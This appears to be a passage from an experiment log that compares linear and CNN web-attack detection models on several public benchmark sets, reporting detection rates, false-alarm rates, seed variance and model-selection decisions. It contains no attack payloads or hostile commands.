| Set | Detection v4 | Detection v5 | False alarms v4 | False alarms v5 | AUC v4 | AUC v5 |
|---|---|---|---|---|---|---|
| Validation | 98.70 (98.61–98.79) | 98.79 (98.64–99.01) | 1.05 (0.46–2.15) | 0.92 (0.38–1.67) | 0.9986 | 0.9986 |
| Injected test | 98.99 (98.88–99.05) | 99.06 (98.93–99.29) | 0.33 (0.21–0.39) | 0.28 (0.19–0.34) | 0.9992 | 0.9991 |
| CSIC 2010 | 19.56 (19.48–19.72) | 19.36 (18.79–19.68) | 0.05 (0.04–0.06) | 0.04 (0.03–0.05) | 0.6105 | **0.7116** |
| SR-BH 2020 | 48.94 (45.06–55.19) | 48.57 (43.71–53.60) | 6.83 (6.09–7.83) | 7.00 (6.35–7.70) | 0.8453 | 0.8567 |
| SR-BH 2020, X-WAD labels | 43.59 (39.97–49.24) | 43.51 (39.24–47.95) | 0.35 (0.28–0.47) | 0.33 (0.25–0.43) | 0.9084 | 0.9170 |
| ECML/PKDD 2007 | 92.84 (92.59–93.09) | 92.27 (91.24–93.39) | 12.87 (12.46–13.24) | **11.72 (10.90–12.95)** | 0.9604 | 0.9622 |
| ModSec-WP | 92.69 (92.33–92.96) | 91.57 (84.49–93.51) | 0.47 (0.27–0.75) | 0.40 (0.28–0.54) | 0.9836 | 0.9884 |
| ATRDF 2023 | 39.03 (38.60–39.30) | 39.50 (38.96–40.04) | 0.29 (0.01–1.36) | 0.04 (0.01–0.10) | 0.8028 | 0.8076 |
| ModSecurity logs (body logged) | 36.08 (30.80–49.44) | 31.47 (28.74–35.57) | – | – | – | – |

Effects (v5 minus v4, points, option C, method distinct):

- **Validation and injected test:** detection +0.08 and +0.07, false alarms −0.12 and −0.05; none
  is clear. With the method request also none (validation +0.10 / −0.08, injected test +0.09 /
  −0.11).
- **Clear:** ECML false alarms −1.14 (4 of 5 seeds; spread 0.78), CSIC AUC +0.10 (5/5; 0.61 →
  0.71), ECML ldapi detection −3.42, ModSec-WP sqli +0.18. Option B: validation detection +0.17,
  injected test +0.22, ModSec-WP +0.65 and ATRDF +1.03 (all clear).
- **ModSec-WP detection −1.13 (not measurable):** one seed. Seed 2029 finds only 12.6% of the
  type "other" (v4 seeds: 92.7–99.1%): 1,770 XML-RPC login attempts (`wp.getUsersBlogs` with a
  user name and a password, no attack text) that v4 finds through the XML body. The other four v5
  seeds find 93.2–93.5% of ModSec-WP (v4: 92.3–93.0).
- **ModSecurity logs** −4.61 (4 of 5 seeds, not measurable; the spread of v4 is 18.64).

### B5 check set (normal requests with unseen B5 values)

`b5-check-set`: the share of the 6,716 check requests above the validation threshold of each
seed (option C, distinct), so a false-alarm rate. The values are from the val split, so the model
did not train on them, but they come from the same generator: this shows that the forms were
learned, not that real traffic of other sites is fixed.

| Kind | v4 | v5 | Effect |
|---|---|---|---|
| `ua` (2,102 requests) | 2.28 (0.67–3.52) | 0.64 (0.24–1.19) | −1.64 (4/5) |
| `headers` (1,159) | 1.17 (0.78–1.73) | 0.86 (0.43–1.55) | −0.31 (3/5) |
| `text` (2,431) | 1.16 (0.58–2.14) | 1.04 (0.45–1.73) | −0.13 (3/5) |
| `quote` (1,024) | 46.64 (46.39–47.07) | 1.76 (1.07–2.25) | **−44.88** (5/5) |
| All (6,716) | 8.45 (7.71–8.74) | 0.99 (0.48–1.61) | **−7.45** (5/5) |

v4 marks almost half of the short normal values with an apostrophe or a backslash (`O'Brien`,
`CORP\alice`) as attacks; v5 marks 1.8%.

### Character CNN: `cnn-v5` against `cnn-v1` (3 seeds, option C)

The CNN of [CNN model](cnn-model.md) with the `cnn-v1` settings, trained on `training-set-v5`
(seeds 2026–2028, `cnn-v5`), paired by seed with `cnn-v1` and `cnn-v1-seeds` (`cnn-v5-vs-v1`).
Clear = all 3 seeds have the sign of the mean and the mean is larger than the spread of the 3
`cnn-v1` seeds. The chosen epochs were 5, 3 and 3 (`cnn-v1`: 5, 3 and 1). Time: 52 minutes (cache
2.4, training 13.6 + 12.4 + 12.4, scoring 11); largest process 2.9 GB, GPU 5.0 GB.

| Set | Detection cnn-v1 | Detection cnn-v5 | False alarms cnn-v1 | False alarms cnn-v5 | AUC cnn-v1 | AUC cnn-v5 |
|---|---|---|---|---|---|---|
| Validation | 99.45 (99.23–99.67) | 99.54 (99.33–99.67) | 0.33 (0.23–0.47) | 0.31 (0.20–0.39) | 0.9993 | 0.9994 |
| Injected test | 99.37 (99.13–99.75) | 99.50 (99.13–99.76) | 0.47 (0.23–0.72) | 0.96 (0.31–1.93) | 0.9994 | 0.9994 |
| CSIC 2010 | 18.94 (18.20–19.33) | 18.72 (18.41–19.27) | 0.45 (0.18–0.83) | 0.06 (0.01–0.12) | 0.4350 | 0.7186 |
| SR-BH 2020 | 64.83 (61.53–67.56) | 67.55 (64.09–69.46) | 11.48 (11.18–11.81) | 11.41 (9.13–13.58) | 0.8606 | 0.8420 |
| SR-BH 2020, X-WAD labels | 59.22 (57.14–61.14) | 60.93 (57.02–63.04) | 1.78 (0.88–2.56) | 2.12 (0.78–4.52) | 0.9200 | 0.8822 |
| ECML/PKDD 2007 | 92.71 (88.56–96.52) | 94.79 (93.07–95.98) | 14.99 (10.47–20.86) | 16.43 (8.53–21.63) | 0.9639 | 0.9729 |
| ModSec-WP | 95.43 (94.69–96.53) | 93.48 (90.02–95.65) | 19.27 (3.36–50.66) | 4.22 (3.31–5.47) | 0.9660 | 0.9773 |
| ATRDF 2023 | 56.41 (55.70–56.79) | 58.00 (55.45–60.05) | 1.87 (0.01–2.80) | 0.03 (0.00–0.07) | 0.8168 | 0.8162 |
| ModSecurity logs (body logged) | 41.10 (23.08–71.65) | 44.02 (28.69–65.90) | – | – | – | – |

- **No effect is clear** with 3 seeds, except ATRDF sqli detection (97.5 → 99.1). The spread of
  the `cnn-v1` seeds is large (ModSec-WP false alarms 47.3 points, CSIC AUC 0.47), so the rule
  can show little.
- **The CNN false alarms on other sites are lower and much more stable:** ModSec-WP 3.3–5.5%
  (`cnn-v1`: 3.4–50.7; seed 2028: 50.66 → 3.31, where `cnn-v1` marked the WordPress User-Agent),
  ATRDF 0.00–0.07% (0.01–2.80; in `cnn-v1` the old Firefox User-Agent), CSIC 0.01–0.12%
  (0.18–0.83; in `cnn-v1` the accented names), and the CSIC AUC is 0.70–0.74 (0.19–0.66). All
  three seeds move in this direction on ATRDF and CSIC.
- **Not fixed:** ECML false alarms 14.99 → 16.43 (two seeds lower, but seed 2027 10.47 → 21.63),
  and SR-BH X-WAD false alarms 1.78 → 2.12 (seed 2026 1.90 → 4.52, the other two lower).
- **Injected test:** false alarms 0.47 → 0.96, higher in 2 of 3 seeds (seed 2026: 0.47 → 1.93). Not
  clear by the rule, but it is the one number that the decision rule watches and that went up.
  ModSec-WP detection 95.43 → 93.48 (seed 2026: 96.53 → 90.02).

### v5 linear and cnn-v5 together

`combine_scores.py --linear seeds-v5 --cnn-runs cnn-v5 --set training-set-v5` (no training, 15
minutes, 2.5 GB; output `v5-cnn-combo`): the same four combinations and the same rule as
[v4 + CNN](cnn-model.md#v4--cnn), seeds 2026–2028. The linear model alone in this run gives exactly
the `seeds-v5` results (0 different values). Detection / false alarms in %, option C, distinct;
**bold**: clear effect against v5 linear (all 3 seeds with the sign of the mean, larger than the
spread of the 5 `seeds-v5` seeds); only the clear effects of (a), (b) and (c) are marked.

| Set | v5 linear | cnn-v5 | (a) mean prob. | (b) mean logit | (c) AND | (d) mean request |
|---|---|---|---|---|---|---|
| Validation | 98.85 / 1.28 | 99.54 / 0.31 | **99.54** / 0.58 | **99.61** / 0.36 | 98.76 / 0.09 | 99.59 / 0.78 |
| Injected test | 99.12 / 0.31 | 99.50 / 0.96 | **99.69** / 0.46 | **99.70** / **0.67** | 98.91 / **0.09** | 99.72 / 1.08 |
| CSIC 2010 | 19.55 / 0.05 | 18.72 / 0.06 | 19.01 / **0.08** | 18.78 / 0.06 | **17.37** / **0.01** | 19.17 / 0.09 |
| SR-BH 2020, X-WAD labels | 44.52 / 0.35 | 60.93 / 2.12 | **56.26** / **1.97** | **59.85** / **2.06** | 43.51 / 0.32 | 59.02 / 2.05 |
| ECML/PKDD 2007 | 92.65 / 11.70 | 94.79 / 16.43 | **96.36** / **18.09** | **96.40** / **16.54** | **90.16** / **5.87** | 97.63 / 24.56 |
| ModSec-WP | 93.34 / 0.47 | 93.48 / 4.22 | 95.57 / **4.28** | 95.49 / **4.16** | 90.61 / 0.35 | 96.08 / 7.89 |
| ATRDF 2023 | 39.50 / 0.06 | 58.00 / 0.03 | **50.93** / 0.18 | **56.23** / 0.06 | 39.45 / 0.00 | 52.66 / 0.34 |
| ModSecurity logs (detection) | 32.45 | 44.02 | **60.54** | **52.16** | 27.91 | 64.59 |

- By the rule of `combine_scores.py` (not clearly worse than the linear model on validation and on
  the injected test; then the best validation detection): kept (a) mean prob. and (c) AND;
  rejected (b) mean logit and (d) mean request (injected-test false alarms, clear). Chosen: (a).
- With the v5 data the mean no longer fails on CSIC: (a) has 0.08% CSIC false alarms (v4 + cnn-v1:
  33.4%). But (a) still adds false alarms on ECML (+6.38, clear), ModSec-WP (+3.81) and SR-BH
  X-WAD (+1.61), and finds more on ATRDF (+11.42), SR-BH X-WAD (+11.73) and the ModSecurity logs
  (+28.09).
- (c) AND has the fewest false alarms (ECML 5.87%, injected test 0.09%) and finds a little less.
- So no combination replaces the linear model yet: validation does not see the test-set false
  alarms, and the CNN needs more seeds.

### B5 decision

The rule, set before the runs: B5 is kept when it is not clearly worse than the base on validation
and on the injected test (detection and false alarms, the clear rule).

- **Linear model: kept.** v5 against v4 has no clear effect on validation or the injected test,
  with either threshold method. v5 replaces v4 as the main linear setting. Clear gains on the test
  sets: ECML false alarms −1.14, CSIC AUC +0.10; and the B5 check set 8.45% → 0.99%. A single
  final model `baseline-v5` (with `evaluate_model.py`, the rules and the open-appsec sample) is not
  made yet.
- **CNN: kept by the rule** (no clear effect on validation or the injected test with 3 seeds). Its
  false alarms on ModSec-WP, ATRDF and CSIC are now low in all seeds. But the injected-test false
  alarms went up in 2 of 3 seeds (mean 0.47 → 0.96), so the CNN still needs more seeds before it
  can replace or join the linear model.
- **Caveat:** the four kinds of values were chosen from the error analysis of test-set false alarms,
  so the test-set gains are optimistic, although no test value was copied.

## Baseline v5

On 7 December 2026. Step B5 was kept, so v5 is the main linear model. `baseline-v5` is
`train_model.py --version v5`: the fixed v3/v4 setting (weight sqrt(copies), alpha 1e-6, 3 passes,
type cap 25%, feature version 2, base64, threshold method distinct; no grid) on `training-set-v5`,
seed 2026. The numbers come from `data/processed/model/baseline-v5/manifest.json`,
`baseline-v5/eval/`, `threshold-methods-v3/`, `deser-rule-v1-v5/` and
`openappsec-compare-v5-rules/` (each `manifest.json`).

Checks: `baseline-v5` has exactly the coefficients and the thresholds (both methods, options A–C)
of seed 2026 of `seeds-v5`; the seed preset `v5` now compares seed 2026 with `baseline-v5`.
`threshold-methods-v3` gives the same v2, v3 and v4 thresholds as `threshold-methods-v2`.

Time and memory (limit 5 GB): training 26 minutes with 1 worker (5.0 GB; with 2 workers the run
was stopped by the memory limit in pass 2), evaluation 9 minutes (1.6 GB), thresholds 1.5, rule 2.7
and open-appsec sample 1.4 minutes.

**Validation** (option C, threshold 1.288): detection 98.77%, false alarms 1.51% on untouched and
1.51% on swap requests, AUC 0.9985 (v4: threshold 1.295, 98.61%, 0.46%, 0.47%, 0.9987). One cookie
value (`cqgcbzvqgcbzv…`, 151 normal requests) gives 1.0 point of these false alarms: the method
distinct counts it once, so it does not move the threshold. In the 5 seeds of v5 the validation
false alarms are 0.38–1.67% (v4 0.46–2.15%), so seed 2026 is a high one. With the method request
the threshold is 1.595: 0.39% false alarms and 98.49% detection.

### Final model `baseline-v5` (seed 2026)

Option C, detection / false alarms at the validation threshold, on the whole test sets. One model,
so read it with the seed table of [step B5](#linear-model-v5-against-v4-5-seeds-option-c).

| Test set | v4 C | v5 C | v5 AUC (v4) | v5 det. at 1% on the set (v4) | v5 B | v5 C OR path rule (v4) |
|---|---|---|---|---|---|---|
| Injected test | 98.88 / 0.21 | 99.00 / 0.30 | 0.9992 (0.9992) | – | 99.32 / 0.48 | – |
| ModSec-WP | 92.96 / 0.27 | 93.21 / 0.54 | 0.9898 (0.9841) | 93.87 (94.64) | 93.96 / 1.01 | 93.21 / 0.55 (92.96 / 0.28) |
| ECML/PKDD 2007 | 92.63 / 13.24 | 92.82 / 11.01 | 0.9656 (0.9589) | 62.59 (60.68) | 90.58 / 13.26 | 93.02 / 13.31 (92.84 / 15.48) |
| SR-BH 2020, X-WAD labels | 42.94 / 0.32 | 43.49 / 0.32 | 0.9419 (0.8994) | 54.53 (49.28) | 48.72 / 0.43 | 44.01 / 0.40 (43.46 / 0.40) |
| SR-BH 2020, original labels | 48.49 / 6.50 | 48.57 / 6.97 | 0.8739 (0.8403) | 11.35 (11.62) | 54.51 / 7.79 | 49.25 / 7.04 (49.17 / 6.57) |
| ATRDF | 39.01 / 0.01 | 38.96 / 0.05 | 0.7811 (0.7850) | 40.17 (40.98) | 37.06 / 1.45 | 38.96 / 0.05 (39.01 / 0.01) |
| CSIC 2010 | 19.54 / 0.06 | 19.64 / 0.05 | 0.7393 (0.6064) | 21.46 (20.22) | 20.22 / 0.08 | 24.59 / 0.05 (24.49 / 0.06) |
| ModSecurity logs (attacks only, body logged) | 33.36 | 30.14 | – | – | 33.33 | 91.24 (91.79) |

- ECML false alarms 13.24% → 11.01% and a better ranking (AUC 0.9589 → 0.9656); CSIC AUC 0.61 →
  0.74 and SR-BH X-WAD AUC 0.90 → 0.94. These follow the seed means of step B5.
- ModSec-WP false alarms 0.27% → 0.54% (option B 0.45% → 1.01%) and ATRDF option B 0.11% → 1.45%:
  this seed has more false alarms there than `baseline-v4` (the seed means of v5: ModSec-WP 0.40%,
  ATRDF 0.04%, option C).
- Per attack type (option C, v4 → v5): ATRDF the same within 0.3 points (log4shell 32.3 → 32.3,
  cmdi 46.9 → 46.9, sqli 57.3 → 57.1); ModSec-WP cmdi 61.3 → 61.8, xss 85.8 → 86.3; SR-BH X-WAD
  cmdi 85.4 → 80.3, sqli 58.6 → 58.9.

### Rules beside `baseline-v5`

`deser_rules.py --model baseline-v5` (`deser-rule-v1-v5`). Detection / false alarms in %:

| Set | Rule alone | v5 | v5 OR deser rule | v5 OR deser OR path rule | v4 OR deser OR path rule |
|---|---|---|---|---|---|
| Validation | 0 / 0 | 98.77 / 1.51 | 98.77 / 1.51 | 98.79 / 1.51 | 98.63 / 0.46 |
| Injected test | 1.35 / 1.27 | 99.00 / 0.30 | 99.00 / 1.57 | 99.00 / 1.57 | 98.88 / 1.48 |
| ModSec-WP | 0 / 0 | 93.21 / 0.54 | 93.21 / 0.54 | 93.21 / 0.55 | 92.96 / 0.28 |
| ECML/PKDD 2007 | 0 / 0 | 92.82 / 11.01 | 92.82 / 11.01 | 93.02 / 13.31 | 92.84 / 15.48 |
| SR-BH 2020, X-WAD labels | 0 / 0 | 43.49 / 0.32 | 43.49 / 0.32 | 44.01 / 0.40 | 43.46 / 0.40 |
| ATRDF | 20.68 / 0 | 38.96 / 0.05 | **59.64 / 0.05** | 59.64 / 0.05 | 59.69 / 0.01 |
| CSIC 2010 | 0 / 0 | 19.64 / 0.05 | 19.64 / 0.05 | 24.59 / 0.05 | 24.49 / 0.06 |
| ModSecurity logs (attacks only) | 0.03 | 30.14 | 30.15 | 91.26 | 91.80 |

ATRDF per type, v5 → v5 OR deser rule: "other" (the pickle cookies, 13,954) 0.09% → 99.84%; the
other types do not change (log4shell 32.31%, cmdi 46.94%, sqli 57.06%, xss 50.11%, crlf 0.21%,
path traversal 100%). The rule is the same as with v4, so its own alarms do not change.

### Against open-appsec (sample)

`compare_openappsec.py --analyze-only --model baseline-v5 --deser-rule` on the same 55,000 sampled
requests and open-appsec events (`openappsec-compare-v5-rules`). The table is in the
[open-appsec comparison](openappsec-comparison.md#v5-with-the-rules). At open-appsec's High+ false
alarms, v5 OR both rules finds 82.4% of the ATRDF sample (v4: 70.5%; open-appsec 63.9%), 95.0% of
ModSec-WP (v4 95.8%; open-appsec 86.7%) and 55.8% of SR-BH X-WAD (v4 51.3%; open-appsec 63.2%).

## Bigger validation set

On 7 December 2026. Question: does a bigger validation set of unseen sites give the CNN
thresholds that hold on the injected test? With 5 seeds, `cnn-v5` finds clearly more attacks than
v5 (linear), but it has clearly more false alarms on the injected test (0.28 → 1.02) and on four
test sets, while its validation false alarms are 0.36%. Validation has only 80 sites (10%).
Commands and rules: [model plan](model-plan.md#bigger-validation-set).

**Short answer.** A site-balanced threshold on the old validation does not fix the CNN false
alarms (step 1a). With the bigger validation set (203 sites instead of 80), the CNN has about the
same injected-test false alarms as the linear model on the same split (0.51 against 0.43, not
clear) and the same detection, so by the rule set before the runs the CNN becomes the recommended
main model ([decision](#decision)). It is not stable over seeds, and on the test sets it trades
detection on ECML and CSIC for detection on ATRDF and SR-BH. The one final CNN, chosen on
validation, fails the injected-test guard, so linear v5 + rules stays the main system
([final CNN](#final-cnn-cnn-final-val30)).

### Step 1a: false alarms per site (current split, no training)

`site_false_alarms.py` scores the validation and injected-test requests of `training-set-v5` with
the 5 `seeds-v5` models and the 5 `cnn-v5` models (`cnn-v5`, `cnn-v5-seeds`;
`site-false-alarms-v5`, 98 seconds, 2.6 GB). Validation has 80 sites and the injected test 81
(15,000 untouched normal requests each). Means of the 5 seeds (lowest–highest), option C:

| Model, threshold | Validation false alarms | Sites with a false alarm | Top site | Injected-test false alarms | Sites with a false alarm | Top site | Top 3 sites |
|---|---|---|---|---|---|---|---|
| v5 (linear), distinct | 0.92 (0.38–1.67) | 17.2 (13–21) | 54% | 0.28 (0.19–0.34) | 17.6 (16–20) | 32% | 47% |
| cnn-v5, distinct | 0.36 (0.20–0.56) | 15.4 (12–19) | 30% | 1.02 (0.31–1.93) | 24.4 (14–33) | 47% (21–72) | 65% |
| v5 (linear), site-distinct | 0.53 | 15.4 | 45% | 0.31 | 19.0 | 30% | 47% |
| cnn-v5, site-distinct | 0.48 | 17.8 | 28% | 1.08 (0.36–1.97) | 25.8 | 46% | 64% |
| cnn-v5, site-request | 0.87 | 30.2 | 22% | 1.53 (0.77–2.23) | 36.6 | 34% | 55% |

- The CNN false alarms on the injected test are not one site: 14–33 of the 81 sites have one
  (v5: 16–20). One site gives about half of them (21–72% by seed), so the mean is unstable.
- On validation, the CNN false alarms are spread over 12–19 sites, and no site has a large share.
  So validation does not miss one strange site; the CNN alarms on other values of other sites.
- **Site-balanced thresholds do not fix it.** "site-distinct": each site has the weight 1, shared
  by its distinct top values; "site-request": shared by its requests. Both are chosen on
  validation only. For the CNN the site-distinct threshold is lower in 4 of 5 seeds (2026: 1.94
  → 1.48; one seed: the same), so the injected-test false alarms go up (1.02 → 1.08 and 1.53).
  Against v5 (distinct) they are still clearly higher (+0.80 and +1.25, 5 of 5 seeds). For v5
  the site-balanced thresholds lower the validation false alarms (0.92 → 0.53, not clear) and
  change the injected test by +0.03 (not measurable).

### The new split (`training-set-v5-val30`)

`build_training_set.py --version v5-val30` moves 25% of the train-split sites to validation (a
second keyed hash of the site file). Everything else is the v5 build. Checks: the test-split
sites, the attack-value split and the B4/B5 value splits are the same; `test-requests.jsonl.gz`
has the sha256 of `training-set-v5` (`af166a49…`, checked against its manifest and recorded in the
new manifest); the attack rows are the same number (188,966); the B5 rows are in training.

| Split | v5 sites | v5 requests | New sites | New requests |
|---|---|---|---|---|
| Train | 531 (77%) | 794,077 | 408 (59%) | 624,113 |
| Validation | 80 (12%) | 110,065 | 203 (29%) | 280,029 |
| Injected test | 81 (12%) | 136,100 | 81 (12%) | 136,100 |

- Training rows: 1,318,867 normal and 188,966 attack (v5: 1,601,684 and 188,966).
- Validation sample: 38,000 normal, 19,000 attack and 19,000 swap requests (v5: 15,000, 7,500,
  7,500). The rule of v5 (a uniform sample of the requests of all validation sites) at about the
  same share of each site (13.6%). All 203 sites are in the normal sample (17–1,074 normal
  requests per site, median 169).
- The B4 and B5 check sets (705 and 6,716 requests) now use the new validation sites.
- The default build does not change: `build_training_set.py --version v5` made again gives the
  same content sha256 for all five files of `training-set-v5` (9.3 minutes, 6.6 GB; the check
  folder was deleted).
- Time and memory: build 10 minutes (6.4 GB with the file cache); feature cache 3.6 minutes (3.23
  GB on disk; deleted after the run); 5 linear seeds with scoring 21 minutes with 1 worker (limit
  4.5 GB: 4.3 GB and 0.3 GB of swap), at the same time as the CNN run.

### (i) Linear: new split against `seeds-v5`

`seeds-v5-val30` (preset `v5` on `training-set-v5-val30`, seeds 2026–2030) against `seeds-v5`,
paired by seed (`val30-linear-vs-v5`; the clear rule of `compare_ablations.py`). This is the
effect of 25% less training data and a bigger validation set together. The validation numbers
are on different validation sets. Means (lowest–highest) in %, option C, distinct:

| Set | Detection v5 | Detection new split | False alarms v5 | False alarms new split |
|---|---|---|---|---|
| Validation (other sets) | 98.79 (98.64–99.01) | 98.90 (98.49–99.08) | 0.92 (0.38–1.67) | 1.27 (0.33–2.17) |
| Injected test | 99.06 (98.93–99.29) | 99.16 (98.73–99.37) | 0.28 (0.19–0.34) | 0.43 (0.27–0.51) |
| CSIC 2010 | 19.36 | 19.62 | 0.04 | 0.05 |
| SR-BH 2020, X-WAD labels | 43.51 | 47.98 | 0.33 | 0.45 |
| ECML/PKDD 2007 | 92.27 | 92.40 | 11.72 | 13.19 (10.02–15.79) |
| ModSec-WP | 91.57 | 93.16 | 0.40 | 0.62 |
| ATRDF 2023 | 39.50 | 39.83 | 0.04 (0.01–0.10) | **0.81 (0.08–1.84)** |
| ModSecurity logs (detection) | 31.47 | 33.93 | – | – |

- No clear effect on the injected test: detection +0.10 (4/5), false alarms +0.14 (4/5; the
  spread of `seeds-v5` is 0.15). So the false alarms go up a little in 4 of 5 seeds.
- Clear: ATRDF false alarms +0.77 (5/5) and validation AUC +0.0004 (5/5; another validation
  set). All other test-set effects are not measurable (most have 4 of 5 seeds higher in
  detection and in false alarms).

### (ii) CNN against the linear model, both on the new split

`cnn-v5-val30` (the `cnn-v5` settings on `training-set-v5-val30`, seeds 2026–2030; chosen epochs
4, 3, 3, 4, 3) against `seeds-v5-val30`, paired by seed (`val30-cnn-vs-linear`,
`cnn_compare.py --rule one-against`). Both models take their thresholds from the new validation
(method distinct). Means in %, option C. **Bold**: clear (at least 4 of 5 seeds have the sign of
the mean, and the mean is larger than the spread of the 5 linear seeds):

| Set | Detection linear → CNN | Effect | False alarms linear → CNN | Effect |
|---|---|---|---|---|
| Validation | 98.90 → 99.19 | +0.30 (4/5) | 1.27 → 0.20 | −1.07 (5/5; spread 1.84) |
| Injected test | 99.16 → 99.18 | +0.02 (2/5) | 0.43 → 0.51 | +0.08 (1/5) |
| CSIC 2010 | 19.62 → 16.88 | **−2.74 (5/5)** | 0.05 → 0.03 | −0.02 (4/5) |
| SR-BH 2020, X-WAD labels | 47.98 → 55.81 | **+7.83 (5/5)** | 0.45 → 0.72 | **+0.27 (5/5)** |
| ECML/PKDD 2007 | 92.40 → 84.66 | **−7.74 (5/5)** | 13.19 → 7.42 | **−5.77 (4/5)** |
| ModSec-WP | 93.16 → 90.71 | −2.45 (2/5) | 0.62 → 2.16 | +1.54 (3/5) |
| ATRDF 2023 | 39.83 → 53.83 | **+14.00 (5/5)** | 0.81 → 0.00 | −0.80 (5/5; spread 1.76) |
| ModSecurity logs (detection) | 33.93 → 26.17 | −7.76 (3/5) | – | – |

- **Injected test: no clear difference.** The CNN false alarms per seed are 1.53, 0.07, 0.48,
  0.33 and 0.13 (linear 0.27–0.51). Seed 2026 has a low threshold (0.36; the other seeds 4.7–6.1)
  and most of the false alarms. With the old split, `cnn-v5` had 1.02 against 0.28 (+0.74, clear).
- The AUC is clearly higher on validation and on the injected test (0.9990 → 0.9995 and 0.9991 →
  0.9995). Detection at 1% false alarms on the set (ranking only): clearly higher on ATRDF
  (+19.5), ECML (+8.9), SR-BH X-WAD (+7.3) and CSIC (+3.4), clearly lower on ModSec-WP (−7.7).
- ATRDF per type: cmdi 46.9 → 100, log4shell 37.3 → 69.5, sqli 58.8 → 83.7 (clear).
- The higher thresholds cost detection on ECML (ldapi 91.4 → 63.3, xpathi 100 → 84.9), CSIC and
  the ModSecurity logs. ModSec-WP false alarms are 3.3–3.5% in 3 seeds (0.13% and 0.37% in the
  others).
- The two CNN runs (`cnn-v5`, `cnn-v5-val30`) differ in training data and in validation, so this
  does not show the effect of the bigger validation alone. The old `cnn-v5` models cannot use the
  new validation: 123 of its sites were their training sites.

### (iii) v5 + CNN against the linear model, both on the new split

`combine_scores.py` with the 5 seeds of `seeds-v5-val30` and `cnn-v5-val30`
(`v5-cnn-combo-val30`), thresholds from the new validation (method distinct; AND uses the two
thresholds). The linear model in this run has exactly the results of `seeds-v5-val30` (check: 0
different values). Detection / false alarms in %, mean of 5 seeds, option C. **Bold**: clear
against the linear model (the rule of (ii)). "OR rules": model OR deserialization rule OR path
rule:

| Set | Linear | CNN | v5 + CNN, mean prob. | v5 + CNN, AND |
|---|---|---|---|---|
| Validation | 98.90 / 1.27 | 99.19 / 0.20 | **99.60** / 0.40 | 98.59 / 0.09 |
| Injected test | 99.16 / 0.43 | 99.18 / 0.51 | 99.66 / **0.76** | 98.77 / **0.08** |
| Injected test, OR rules | 99.16 / 1.69 | 99.18 / 1.54 | 99.66 / 1.80 | 98.77 / **1.35** |
| CSIC 2010 | 19.62 / 0.05 | **16.88** / 0.03 | 19.40 / 0.07 | **16.17** / **0.01** |
| SR-BH 2020, X-WAD labels | 47.98 / 0.45 | **55.81** / **0.72** | **57.32** / **0.83** | 45.91 / 0.37 |
| ECML/PKDD 2007 | 92.40 / 13.19 | **84.66** / **7.42** | 95.40 / 16.84 | **81.99** / **3.67** |
| ModSec-WP | 93.16 / 0.62 | 90.71 / 2.16 | **95.21** / **2.45** | **88.39** / **0.21** |
| ATRDF 2023 | 39.83 / 0.81 | **53.83** / 0.00 | **50.67** / 0.11 | 39.62 / 0.00 |
| ATRDF, OR rules | 60.52 / 0.81 | 74.52 / 0.00 | 71.35 / 0.11 | 60.31 / 0.00 |
| ModSecurity logs (detection; OR rules) | 33.93 (91.35) | 26.17 (91.08) | **49.25** (92.62) | **19.98** (90.14) |

- On the injected test the deserialization rule adds about 1 point of false alarms to every model
  (rule alone 1.27%, as with `baseline-v5`).
- Mean prob. has the best validation detection (+0.71, clear), but clearly more injected-test
  false alarms (+0.33, 4 of 5 seeds).
- AND has clearly fewer injected-test false alarms (−0.35) and the fewest false alarms on every
  test set, but lower detection (injected test −0.40 in 5 of 5 seeds, not larger than the spread
  0.64; ECML, CSIC, ModSec-WP and the ModSecurity logs clearly lower).

### Decision

The rule, set before the runs: the CNN or v5 + CNN becomes the recommended main model only if,
with thresholds from the bigger validation, its injected-test false alarms are not clearly higher
than the new-split linear model and its injected-test detection is not clearly lower. Among the
models that pass, `combine_scores.py` takes the highest validation detection, then the lowest
injected-test false alarms. The six test sets are for information.

- CNN: false alarms +0.08 (1 of 5 seeds), detection +0.02. **Passes.**
- v5 + CNN, AND: false alarms −0.35 (clear, fewer), detection −0.40 (not clear). **Passes.**
- v5 + CNN, mean prob.: false alarms +0.33 (clear). **Fails.**
- Chosen by the order: **the CNN** (validation detection 99.19 against 98.59 for AND).

So, by the rule, the CNN setting (`cnn-v5` settings, trained on `training-set-v5-val30`, threshold
from its validation) is now the recommended main model, with the deserialization and path rules
beside it. (Later step: the one final CNN, chosen on validation, fails the injected-test guard, so
linear v5 + rules stays the main system; see [final CNN](#final-cnn-cnn-final-val30).) Points to read with it (test sets, for information only):

- It is not stable over seeds: seed 2026 has 1.53% injected-test false alarms, and three seeds have
  3.3–3.5% on ModSec-WP (linear 0.5–0.8%).
- Its thresholds are high, so it misses more on ECML (−7.7), CSIC (−2.7) and the ModSecurity logs;
  it finds much more on ATRDF (+14.0) and SR-BH X-WAD (+7.8, with +0.27 false alarms).
- One final CNN model (one seed, its full evaluation and the open-appsec sample, as for
  `baseline-v5`) is not made yet. The seed must be chosen on validation only.

Step 1a showed that a site-balanced threshold alone does not fix the CNN injected-test false
alarms. With the bigger validation set, the mean falls from 1.02 to 0.51; four of five seeds are
at or below the linear model.

### Time and memory (step 2)

Each job ran alone (limit 8 GB of RAM and 1.5 GB of swap):

| Job | Time | Memory |
|---|---|---|
| `cnn-v5-val30` (5 seeds, scoring) | 72 minutes: 641–713 s per seed (119 s per epoch, 5 epochs each), scoring 16 minutes | process 4.2 GB, cgroup 6.6 GB with the file cache, no swap; GPU 5.0 GB |
| `val30-cnn-vs-linear` | a few seconds | – |
| `v5-cnn-combo-val30` | 20 minutes (ATRDF 9) | process 3.6 GB, cgroup 4.3 GB |

The first CNN run was stopped after 2 of 5 seeds because it ran beside a check build (limits 4.5
and 5 GB) and the machine was low on memory; it was run again alone with `--force`. The CNN cache
`cnn-cache-v1-training-set-v5-val30/` (221 MB) and the score files `cnn-v5-val30-scores/` (92 MB)
are kept (not in git).

## Final CNN (`cnn-final-val30`)

On 7 December 2026. One CNN model from the 5 seeds of `cnn-v5-val30`, chosen on validation only,
with its rules and the open-appsec sample. The rules for the seed and for the main system were set
before the choice.

### Why seed 2026 has a threshold of 0.36

Validation only (the 38,000 normal requests of `training-set-v5-val30`):

- **No bug.** The threshold in the manifest is the one recomputed from `model-2026.pt` (0.3624);
  the epoch table of the run has the same value; all five models give logits on the same scale
  (field logits from about −39 to +34); the model files are those of the second run (times and
  sha256 in the manifest). Nothing was changed or scored again.
- **The threshold level moves between epochs** of the same seed: seed 2026 7.79, 5.01, 0.35, 0.36,
  1.70; seed 2028 2.58, 2.77, 4.75, 2.66, 1.83. The CNN logits are not calibrated.
